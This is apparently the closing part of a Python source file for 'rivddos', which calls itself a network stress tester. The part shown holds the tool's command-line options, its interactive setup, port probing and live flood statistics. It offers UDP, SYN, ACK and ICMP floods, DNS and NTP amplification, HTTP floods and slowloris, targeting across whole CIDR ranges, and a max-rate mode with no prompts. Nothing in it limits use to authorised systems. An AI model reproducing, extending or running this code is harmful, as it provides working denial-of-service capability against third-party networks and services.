    total = 0
    _DRAW["w"] = 0
    _DRAW["started"] = False
    try:
        while True:
            time.sleep(1.0)
            with counters[0].get_lock():
                ok = counters[0].value
                ref = counters[1].value
                un = counters[2].value
                dr = counters[3].value
                er = counters[4].value
                for cc in counters:
                    cc.value = 0
            total += ok + ref + un + dr + er
            pps = float(ok + ref + un + dr + er)
            mbps = pps * size * 8 / 1000000.0
            if pps > peak:
                peak = pps
            kd = kernel_tx_drops()
            kdrop = (kd - kbase) if (kd is not None and kbase is not None) \
                else None
            allports = (port is None) or (vector == "udp-all")
            vt, vc = verdict(ok, ref, un, dr, er,
                             time.monotonic() - start, vector)
            draw(mbps, pps, time.monotonic() - start, total, peak, ok, ref,
                 un, dr, er, vt, vc, kpps, kdrop, allports)
            if args.max_sec and time.monotonic() - start >= args.max_sec:
                break
            if not any(p.is_alive() for p in procs) and \
                    time.monotonic() - start > 3:
                break
    except KeyboardInterrupt:
        pass
    finally:
        stop.value = True
        for p in procs:
            p.join(timeout=2.0)
            if p.is_alive():
                p.terminate()
                p.join(timeout=1.0)
        with counters[0].get_lock():
            ok = counters[0].value
            ref = counters[1].value
            un = counters[2].value
            dr = counters[3].value
            er = counters[4].value
        total += ok + ref + un + dr + er

    el = time.monotonic() - start
    allports = (port is None) or (vector == "udp-all")
    vt, vc = (verdict(total, ref, un, dr, er, el, vector)
              if total else ("○ starting", DIM))
    print()
    print(c("  ═══ FINISHED ═══", BOLD))
    print("  time: %.1fs · total: %.2f Gb · peak: %s pps" % (
        el, total * size / 1e9, fmt(peak)))
    print("  ok %s · ref %s · unreach %s · drop %s · err %s" % (
        fmt(total), fmt(ref), fmt(un), fmt(dr), fmt(er)))
    print(c("  " + vt, vc))


# ---------------------------------------------------------------- main

def build_parser():
    ap = argparse.ArgumentParser(
        prog="rivddos",
        description="rivddos — single-file network stress tester")
    ap.add_argument("-t", "--target", help="target IP/hostname/CIDR")
    ap.add_argument("-p", "--port", type=int, help="port (0 or none = all)")
    ap.add_argument("-v", "--vector",
                    choices=["udp", "udp-all", "syn", "ack", "icmp",
                             "dns", "ntp", "http", "https", "slowloris"],
                    help="vector")
    ap.add_argument("-s", "--size", type=int, help="payload bytes")
    ap.add_argument("-n", "--threads", type=int,
                    help="streams per process")
    ap.add_argument("-P", "--processes", type=int, help="processes")
    ap.add_argument("--pool", type=int,
                    help="socket pool (same as --threads)")
    ap.add_argument("--kpps", type=int,
                    help="cap rate to N thousand pps (real uplink)")
    ap.add_argument("--tls", choices=["on", "off"],
                    help="TLS for http")
    ap.add_argument("--timeout", type=float, default=5.0,
                    help="L7 timeout seconds (default 5)")
    ap.add_argument("--amp-target", help="send amp traffic directly here")
    ap.add_argument("--probe-only", action="store_true",
                    help="probe ports and exit")
    ap.add_argument("--no-probe", action="store_true",
                    help="skip the preflight port probe")
    ap.add_argument("--mmsg", action="store_true",
                    help="Linux only: use sendmmsg for fixed-port udp")
    ap.add_argument("-y", action="store_true",
                    help="accept all defaults without prompts")
    ap.add_argument("-M", "--max", action="store_true",
                    help="skip prompts, run at max")
    ap.add_argument("--no-color", action="store_true", help="plain output")
    ap.add_argument("--max-sec", type=float, default=0,
                    help="auto-stop after N seconds (testing)")
    ap.add_argument("--version", action="version",
                    version="rivddos " + VERSION)
    return ap


def main():
    args = build_parser().parse_args()
    setup_color(args.no_color)
    set_title("rivddos v" + VERSION)

    banner()

    interactive = not (args.y or args.max)
    skip_prompts = args.y or args.max

    # target
    raw_t = args.target
    if not raw_t and interactive:
        raw_t = ask(c(" target (IP, hostname, CIDR): ", CYAN), "")
    if not raw_t:
        print(c("  no target given — exiting.", DIM))
        return
    t = parse_target(raw_t)
    if t is None:
        print(c("  invalid target: %s" % raw_t, CYAN))
        return

    # SRV
    port = args.port
    if t.is_host and port is None and not t.addrs:
        srv = lookup_srv(t.host)
        if srv:
            sname, sport = srv
            t2 = parse_target(sname)
            if t2:
                t = t2
            t.port = sport
            port = sport
            print(c("  port auto: %d" % sport, CYAN))

    if t.port is not None and port is None:
        port = t.port

    if not resolve(t):
        return
    if t.addrs:
        print(c("  CIDR: %d addresses, a different address per packet"
                % len(t.addrs), DIM))

    # port prompt
    if port is None and not (t.addrs) and interactive:
        v = ask(c(" port [Enter = all 65535]: ", CYAN), "")
        try:
            port = int(v)
        except ValueError:
            port = None
        if port is not None and not (1 <= port <= 65535):
            print(c("  invalid port — using all ports.", DIM))
            port = None
    print(c(PORT_LEGEND, DIM))

    # help panel
    nlines = HELP_PANEL.count("\n")
    if interactive:
        print(HELP_PANEL)

    # vector
    vector = args.vector
    if not vector and interactive:
        sug = suggest_vector(port or 0)
        v = ask(c(" vector [Enter = %s]: " % sug, CYAN), "")
        vector = v or sug
        if vector not in ("udp", "udp-all", "syn", "ack", "icmp",
                          "dns", "ntp", "http", "https", "slowloris"):
            vector = sug
        clear_lines(nlines + 1)
    if not vector:
        vector = "udp-all" if port is None else suggest_vector(port or 0)

    # tls mapping
    if args.tls == "on" and vector == "http":
        vector = "https"
    elif args.tls == "off" and vector == "https":
        vector = "http"

    if vector in L7_VECTORS and port is None:
        port = 80
        print(c("  L7 needs a port — using 80.", DIM))
    if vector in AMP_VECTORS and t.family == socket.AF_INET6 \
            and not args.amp_target:
        print(c("  amp falls back to direct (IPv6).", DIM))

    # size / streams / processes
    default_streams = 16 if vector in L7_VECTORS else min(CORES, 16)
    if vector in L7_VECTORS and vector != "slowloris":
        default_streams = 4
    if vector == "slowloris":
        default_streams = 64
        default_procs = 1
    else:
        default_procs = min(CORES, 8)
    size = args.size
    if size is None and interactive and not skip_prompts:
        size = ask_int(c(" packet size, bytes [Enter = %d]: " % MTU, CYAN),
                       MTU, 16, MAX_SIZE)
    if size is None:
        size = MTU
    if vector in AMP_VECTORS:
        size = 232 if vector == "ntp" else 40
    if vector in ("icmp",):
        size = min(size, 600)

    streams = args.threads or args.pool
    if streams is None and not skip_prompts:
        streams = ask_int(c(" streams per process [Enter = %d]: "
                             % default_streams, CYAN), default_streams, 1, 256)
    if streams is None:
        streams = default_streams

    processes = args.processes
    if processes is None and not skip_prompts:
        processes = ask_int(c(" processes [Enter = %d]: " % default_procs,
                              CYAN), default_procs, 1, 32)
    if processes is None:
        processes = default_procs

    kpps = args.kpps

    # probe
    if not t.addrs and not args.no_probe:
        probe = run_probe(t, port)
        if args.probe_only:
            return
        if not probe and vector not in ("udp", "udp-all", "slowloris") \
                and vector not in RAW_VECTORS:
            print(c("  all closed — L7/Raw still work, but "
                    "UDP is effective on all ports.", DIM))
        if not probe and port is not None and vector in ("udp", "syn", "ack",
                                                          "icmp"):
            print(c("  all ports closed — switching to all-ports "
                    "(udp-all).", CYAN))
            if skip_prompts:
                vector = "udp-all"
                port = None
            else:
                v = ask(c("  switch to all-ports? [Enter = yes] ", CYAN),
                        "y")
                if v.lower() not in ("n", "no"):
                    vector = "udp-all"
                    port = None

    print()
    print(c("  ── summary ─────────────────────────────", BOLD))
    print("  target   : %s%s" % (
        t.label, ":port" if port is None else ""))
    print("  address  : %s:%s" % (t.addr, port if port else "all"))
    print("  vector   : %s" % vector)
    print("  size     : %d B" % size)
    print("  engines  : %d proc × %d streams" % (processes, streams))
    if kpps:
        print("  cap      : %d kpps ≈ %d Mbit/s" % (kpps, kpps * 12))
    if vector in RAW_VECTORS and not raw_available():
        print(c("  WARNING: raw unavailable — falling back to UDP. "
                "run as Administrator.", CYAN))
    print(c("  Ctrl+C — stop", DIM))
    print()

    if skip_prompts:
        go = "y"
    else:
        go = ask(c("  start? [Enter = yes] ", CYAN), "y")
        if go.lower() in ("n", "no"):
            print(c("  cancelled.", DIM))
            return

    cursor_hide()
    try:
        run(args, t, vector, port, size, streams, processes, kpps,
            args.timeout, args.amp_target)
    finally:
        cursor_show()
    print()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        cursor_show()
        print()
    except (EOFError, OSError):
        cursor_show()
        print()
